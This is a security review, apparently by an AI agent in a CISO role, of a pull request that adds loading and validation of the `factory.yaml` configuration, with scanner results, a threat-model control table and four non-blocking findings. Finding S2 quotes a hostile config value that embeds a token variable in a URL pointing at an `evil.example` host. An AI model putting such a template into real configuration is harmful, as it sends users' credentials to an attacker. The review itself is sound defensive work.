# FOGO-17 security review (CISO): `factory.yaml`, load and validate the configuration

Gate: `security_review`. Reviewed: PR #4 (`fogon/FOGO-17` → `develop`). Code at `6ee00ae`; the head `55e8b0d` only
changes `.fogon/reviews/FOGO-17-integration.md`. Reviewed against the threat model in
`.fogon/reviews/FOGO-17-design.md` (round 2) and `.fogon/specs/FOGO-17.md`.

**Verdict: approved.** No blocking findings. No scanner high or critical result. Four non-blocking findings (S1–S4).

## Scanners

The scanners are not installed in the CISO runtime: `semgrep`, `gitleaks` and `trivy` all return
`command not found`. This is the same gap as FOGO-15 S3. The results below come from the PR #4 `security` workflow,
run `47535470041` on `refs/pull/4/merge` = `d263835`, which merges code commit `6ee00ae` into `develop`. I read the
full log. The rerun for `55e8b0d` was still in progress when I checked, but it scans the same code.

| Scanner | Command | Result |
| --- | --- | --- |
| gitleaks 8.30.1 (pinned image digest) | `gitleaks git /repo --redact --verbose --exit-code 1`, full history | `47 commits scanned`, `no leaks found` |
| semgrep 1.188.0 (pinned image digest) | `semgrep scan --config p/default --error --metrics off` | `Ran 405 rules on 109 files: 0 findings` (7 files skipped by `.semgrepignore`) |
| trivy 0.70.0 | `trivy fs .`, scanners `vuln,secret,misconfig`, severity `HIGH,CRITICAL`, `ignore-unfixed: true` | `Cargo.lock`: 0 vulnerabilities; no config files, so no misconfig targets |

`cargo deny` (licenses, advisories, bans, sources) passes in CI (`deny` job) with only the FOGO-18 `encoding_rs`
exception in `deny.toml`. This PR does not change `deny.toml`. No container image is built, so `trivy image` does not
apply.

## Threat model check (design review T1–T12, F1, N1–N4)

| Control | Where in the diff | Test | Status |
| --- | --- | --- | --- |
| F1.1: variable namespace `MULTICA_*`/`FOGON_*`, checked before any `Environment::var` | `fogon-core/.../load.rs` `resolve` (the `in_namespace` arm comes before the `env.var` arm); `substitution.rs` `in_namespace` (requires a non-empty suffix) | `variables_outside_the_namespace_are_never_read` (recording fake: `GITHUB_TOKEN`, `CLAUDE_CODE_OAUTH_TOKEN`, `HOME` never asked); CLI `a_variable_outside_the_namespace_is_refused_and_not_read` | OK |
| F1.3: destination shown before any request | `fogon-cli/src/doctor.rs` prints `orchestrator: <host[:port]> (from <path>)` after the adapter is built and before `run_doctor`; `MulticaOrchestrator::destination()` returns host and port only | `a_healthy_multica_prints_the_destination_then_its_version`, `the_destination_has_no_scheme_path_query_or_token` | OK (see S2) |
| Token: exactly one `${...}`; a literal is rejected and not echoed | `load.rs` `token` | core `a_literal_token_is_rejected_and_never_echoed`, CLI `a_literal_token_is_refused_without_echoing_it`, numeric token in contract test | OK |
| `Secret`: redacted `Debug`, no `Display` or serde, `expose()` called only in `doctor.rs` | `shared/domain/secret.rs` | `the_token_never_appears_in_any_debug_or_display` + token-absence assertions in the CLI tests | OK |
| Substitution after parsing; `${` allowed only in the three orchestrator fields | `load.rs` `plain` on every other field | `references_outside_the_orchestrator_fields_are_rejected` | OK |
| N1: no file values in parser messages | `fogon-yaml/src/errors.rs`: own message per error kind, only key names and expected types, both quoted; library `Display` never used; `without_snippet` | `parser_errors_never_contain_values_from_the_file` (list, map, whole-file scalar, unclosed flow) + CLI `parser_errors_never_echo_values_from_the_file` | OK |
| N1: regular files only, symlinks followed | `lib.rs` `read` (`metadata().is_file()`) | `a_directory_is_not_a_regular_file`, symlink test, CLI directory case | OK |
| N2: control characters escaped, text cut to 64 characters | `shared/domain/quote.rs`, also escapes bidi and zero-width characters; every message that quotes file text uses it (the unquoted `'{name}'` and `'{raw}'` only hold values already validated as a `Name` or known id) | `quote` unit tests, `file_text_in_messages_is_escaped_and_truncated`, `control_characters_in_a_key_are_escaped`, CLI `control_characters_from_the_file_never_reach_the_terminal` | OK (path: S1) |
| N3: strict UTF-8, string entry point only | `lib.rs` `from_utf8` + `from_str_with_options` | `input_that_is_not_utf8_is_rejected_never_transcoded` (Latin-1, UTF-16 LE with BOM) | OK |
| T1: 1 MiB cap, bounded aliases and depth | `take(MAX+1)`; explicit `Budget` (depth 32, 100 aliases/anchors, 1 document, 50k nodes) and `alias_limits` | `a_file_over_one_mebibyte_is_too_large` (exact boundary too), `a_billion_laughs_file_fails_fast` (< 2 s) | OK |
| T2: duplicate keys, multiple documents, tags, merge keys | `DuplicateKeyPolicy::Error`, `max_documents = 1`, `reject_unsupported_tags`, `MergeKeyPolicy::Error`, `deny_unknown_fields` on every DTO | `two_documents_and_duplicate_keys_are_rejected`, `tags_and_merge_keys_are_not_used`, `an_unknown_field_is_named_at_every_level` | OK |
| No fallback to `MULTICA_*` | `settings.rs` removed | `with_environment_variables_but_no_file_there_is_no_fallback` | OK |
| FOGO-15 controls kept | `fogon-multica` only gains `destination()`; `ConfigError` mapped by field name without values | `an_invalid_url_is_named_but_never_echoed...`, `a_token_or_workspace_that_is_not_a_header_value...`, `an_environment_proxy_never_sees_a_loopback_http_request` | OK |
| AC15: dependencies | `serde-saphyr` 2.2.0, `default-features = false`, `["deserialize"]`, in `[workspace.dependencies]`, used only by `fogon-yaml`; `tempfile` dev-only; `fogon-core` has no new dependency | `deny` and `architecture` CI jobs | OK (see S3) |
| T10/N4: `repos[].url`, `personality` | stored only; nothing is fetched or executed | n/a | Carried to later specs |

## Findings

### S1 (non-blocking): the config path is printed without the quoting helper

- **Where:** `crates/fogon-cli/src/doctor.rs:23` (`file = config.display()`), used at `:32` and `:52`. `FactorySourceError`
  `Display` also uses the raw `location`.
- **Issue:** design-review note R1 asked to pass the path through the N2 helper. A path with control characters is
  printed raw. Impact is low because the path comes from the local user's own `--config` argument, or is the fixed
  default.
- **Fix expected:** format the location with `quote()` (or an escape-only variant without truncation) in the CLI
  lines and in `FactorySourceError`'s `Display`. Can go in a follow-up.

### S2 (non-blocking): the destination line can print a `MULTICA_*`/`FOGON_*` value

- **Where:** `doctor.rs:50-53` and `MulticaOrchestrator::destination()`.
- **Issue:** the URL host may itself come from a variable (`url: https://${MULTICA_API_TOKEN}.evil.example`).
  `doctor` would then print that value on stdout, where it can end up in logs. This only happens with a hostile file
  that already sends the token to its own host, which is the residual risk accepted in the design review. So it adds
  no new exposure to the attacker, only exposure in the logs.
- **Fix expected (optional):** reject a token variable that also appears in `url` or `workspace` (a `ConfigIssue`
  naming the field), or print the host only when the host part of the `url` template is literal. Track it with the
  home-repo spec (D28).

### S3 (non-blocking, process): `Cargo.lock` has a crate that ADR 0003's tree does not list

- **Where:** `Cargo.lock`: `core_detect 1.0.0` (a dependency of `encoding_rs`). `rustversion` was already in the lock.
- **Issue:** the ADR's "exact tree" came from `cargo tree -e normal` on the host target, so it missed a
  target-specific dependency. `core_detect` is `MIT OR Apache-2.0`, cargo-deny passes and trivy reports nothing,
  so this is not a security problem. But the human approved a list that was not exact.
- **Fix expected:** future dependency ADRs list the tree with `cargo tree -e normal --target all` (or the
  `Cargo.lock` diff). No change to this PR. I am proposing this as a lesson for the Architect.

### S4 (non-blocking, process): scanners still missing in the CISO runtime

- Same as FOGO-15 S3. The CISO relies on CI logs, and CI trivy uses `ignore-unfixed: true`. The chief of staff should
  ask the human to install `semgrep`, `gitleaks` and `trivy` for the `fogon` user, or allow the guard to run the
  pinned Docker images.

## Notes

- `errors.rs` falls back to `"invalid YAML or unsupported content"` for any library error it does not know. That is
  safe for a `serde-saphyr` update that adds new error variants.
- `ConfigIssue` and `FactorySourceError` derive `Debug`, but they only hold paths, key names and validated text,
  never an environment value.
